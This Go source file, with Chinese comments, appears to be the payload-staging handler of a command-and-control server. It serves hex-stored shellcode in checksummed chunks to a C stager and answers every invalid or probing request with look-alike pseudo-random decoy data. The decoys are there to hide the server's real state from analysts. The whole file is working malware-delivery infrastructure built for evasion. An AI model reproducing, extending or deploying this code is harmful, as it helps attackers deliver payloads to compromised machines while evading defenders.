package beaconapi

import (
	"bytes"
	"encoding/hex"
	"fmt"
	"hash/crc32"
	"io"
	"net/http"
	"strconv"
	"time"

	"github.com/gin-gonic/gin"

	"xuantong/internal/fileworker/storage"
)

// stageChunkSize 是 stage 分段拉取的二进制分片大小（与 HTTP 数据面一致）。
const stageChunkSize = 512 * 1024

// stageDecoyTotal 是载荷缺失时伪造的合理总长，避免 stager 无限重试。
const stageDecoyTotal = 4 * 1024 * 1024

// stageIndex 是 stage 载荷的只读索引：
//   - total  ：解码后的二进制总长
//   - prefix ：prefix[i] = 二进制前 i*stageChunkSize 字节的 CRC32
//
// 只缓存分片边界的累计 CRC（O(chunks)），不缓存整份解码后的载荷。
type stageIndex struct {
	size    int64
	modTime time.Time
	total   int64
	prefix  []uint32
	bad     bool
}

// StagePull 是 C stager 的分段拉取通道（RAPI[5]）。
//
// 请求：GET <RAPI[5]>?offset=<n>&checksum=<8位hex CRC32>
// 响应：二进制分片 + Content-Length/X-Stage-Total/X-Stage-Offset/X-Stage-CRC32。
// 错误 checksum、缺载荷、非法 hex、非对齐 offset 一律返回同形诱饵，
// 不暴露真实状态；C stager 由最终 CRC 校验兜底。
func (h *Handler) StagePull(c *gin.Context) {
	offset, err := strconv.ParseInt(c.DefaultQuery("offset", "0"), 10, 64)
	if err != nil || offset < 0 || offset%stageChunkSize != 0 {
		h.writeStageDecoy(c, offset, nil)
		return
	}

	idx, err := h.loadStageIndex()
	if err != nil {
		h.writeStageDecoy(c, offset, nil)
		return
	}
	if offset >= idx.total {
		h.writeStageChunk(c, offset, idx.total, idx.finalCRC(), nil)
		return
	}

	chunkIdx := int(offset / stageChunkSize)
	if chunkIdx >= len(idx.prefix)-1 || !stageChecksumOK(c.Query("checksum"), idx.prefix[chunkIdx]) {
		h.writeStageDecoy(c, offset, idx)
		return
	}

	binLen := int64(stageChunkSize)
	if remain := idx.total - offset; remain < binLen {
		binLen = remain
	}
	body, err := readStageChunk(h.Storage, offset, binLen)
	if err != nil {
		h.log("/fileworker/stage", "读取 stage 分片失败！"+err.Error())
		h.writeStageDecoy(c, offset, idx)
		return
	}

	// 生成覆盖写可能与读并发：读完后重新核对对象指纹，变化则返回诱饵。
	if st, err := h.Storage.Stat(storage.BucketShellcode, ResidentPayloadKey); err != nil ||
		st.Size != idx.size || !st.ModTime.Equal(idx.modTime) {
		h.writeStageDecoy(c, offset, nil)
		return
	}

	h.writeStageChunk(c, offset, idx.total, idx.finalCRC(), body)
}

// finalCRC 返回整个载荷的 CRC32。
func (idx *stageIndex) finalCRC() uint32 {
	if len(idx.prefix) == 0 {
		return 0
	}
	return idx.prefix[len(idx.prefix)-1]
}

// loadStageIndex 读取/构建 stage 索引（single-flight，按 Size+ModTime 失效）。
func (h *Handler) loadStageIndex() (*stageIndex, error) {
	st, err := h.Storage.Stat(storage.BucketShellcode, ResidentPayloadKey)
	if err != nil {
		return nil, err
	}

	h.stageMu.Lock()
	defer h.stageMu.Unlock()
	if h.stage != nil && h.stage.size == st.Size && h.stage.modTime.Equal(st.ModTime) {
		if h.stage.bad {
			return nil, fmt.Errorf("stage 载荷不是合法 hex")
		}
		return h.stage, nil
	}

	idx := &stageIndex{size: st.Size, modTime: st.ModTime}
	if err := buildStageIndex(h.Storage, idx); err != nil {
		idx.bad = true
		h.stage = idx
		h.log("/fileworker/stage", "构建 stage 索引失败！"+err.Error())
		return nil, err
	}
	h.stage = idx
	return idx, nil
}

// buildStageIndex 顺序读取 hex 对象并计算每个分片边界的累计 CRC。
func buildStageIndex(st storage.Driver, idx *stageIndex) error {
	r, err := st.NewReader(storage.BucketShellcode, ResidentPayloadKey)
	if err != nil {
		return err
	}
	defer r.Close()

	table := crc32.MakeTable(crc32.IEEE)
	var crc uint32
	prefix := []uint32{0}
	buf := make([]byte, stageChunkSize*2)
	for {
		n, readErr := io.ReadFull(r, buf)
		if n > 0 {
			raw := buf[:n]
			// 只对最后一段容忍尾部空白（生成器写的是纯 hex；中间空白视为非法）。
			if readErr == io.EOF || readErr == io.ErrUnexpectedEOF {
				raw = bytes.TrimSpace(raw)
			}
			if len(raw) > 0 {
				bin, err := hex.DecodeString(string(raw))
				if err != nil {
					return fmt.Errorf("非 hex 内容：%w", err)
				}
				crc = crc32.Update(crc, table, bin)
				idx.total += int64(len(bin))
				prefix = append(prefix, crc)
			}
		}
		if readErr == io.EOF || readErr == io.ErrUnexpectedEOF {
			break
		}
		if readErr != nil {
			return readErr
		}
	}
	if idx.total == 0 {
		return fmt.Errorf("载荷为空")
	}
	idx.prefix = prefix
	return nil
}

// readStageChunk 从 hex 对象按二进制偏移读取一片并解码。
func readStageChunk(st storage.Driver, offset, binLen int64) ([]byte, error) {
	r, err := st.NewReader(storage.BucketShellcode, ResidentPayloadKey)
	if err != nil {
		return nil, err
	}
	defer r.Close()

	raw := make([]byte, binLen*2)
	n, err := r.ReadAt(raw, offset*2)
	if err != nil && err != io.EOF {
		return nil, err
	}
	if int64(n) != binLen*2 {
		return nil, io.ErrUnexpectedEOF
	}
	return hex.DecodeString(string(raw))
}

// stageChecksumOK 校验请求携带的前缀 CRC32。
func stageChecksumOK(raw string, want uint32) bool {
	if raw == "" {
		return want == 0
	}
	v, err := strconv.ParseUint(raw, 16, 32)
	return err == nil && uint32(v) == want
}

// writeStageChunk 以显式 Content-Length 写出一片（禁止 chunked）。
func (h *Handler) writeStageChunk(c *gin.Context, offset, total int64, finalCRC uint32, body []byte) {
	c.Header("Content-Length", strconv.Itoa(len(body)))
	c.Header("X-Stage-Total", strconv.FormatInt(total, 10))
	c.Header("X-Stage-Offset", strconv.FormatInt(offset, 10))
	c.Header("X-Stage-CRC32", fmt.Sprintf("%08x", finalCRC))
	c.Header("Cache-Control", "no-store")
	c.Header("Connection", "close")
	c.Data(http.StatusOK, "application/octet-stream", body)
}

// writeStageDecoy 返回与正常分片同形的伪随机响应。
// idx != nil 时沿用真实总长与最终 CRC，使请求方无法从响应头判断校验是否通过。
func (h *Handler) writeStageDecoy(c *gin.Context, offset int64, idx *stageIndex) {
	total := int64(stageDecoyTotal)
	finalCRC := uint32(0)
	if idx != nil {
		total = idx.total
		finalCRC = idx.finalCRC()
	}
	var binLen int64
	if offset < total {
		binLen = int64(stageChunkSize)
		if remain := total - offset; remain < binLen {
			binLen = remain
		}
	}
	h.writeStageChunk(c, offset, total, finalCRC, stageDecoyBytes(offset, int(binLen)))
}

// stageDecoyBytes 生成与 offset 绑定的确定性伪随机数据（同偏移可复现）。
func stageDecoyBytes(offset int64, n int) []byte {
	b := make([]byte, n)
	x := uint64(offset) ^ 0x9e3779b97f4a7c15
	for i := range b {
		x ^= x << 13
		x ^= x >> 7
		x ^= x << 17
		b[i] = byte(x)
	}
	return b
}
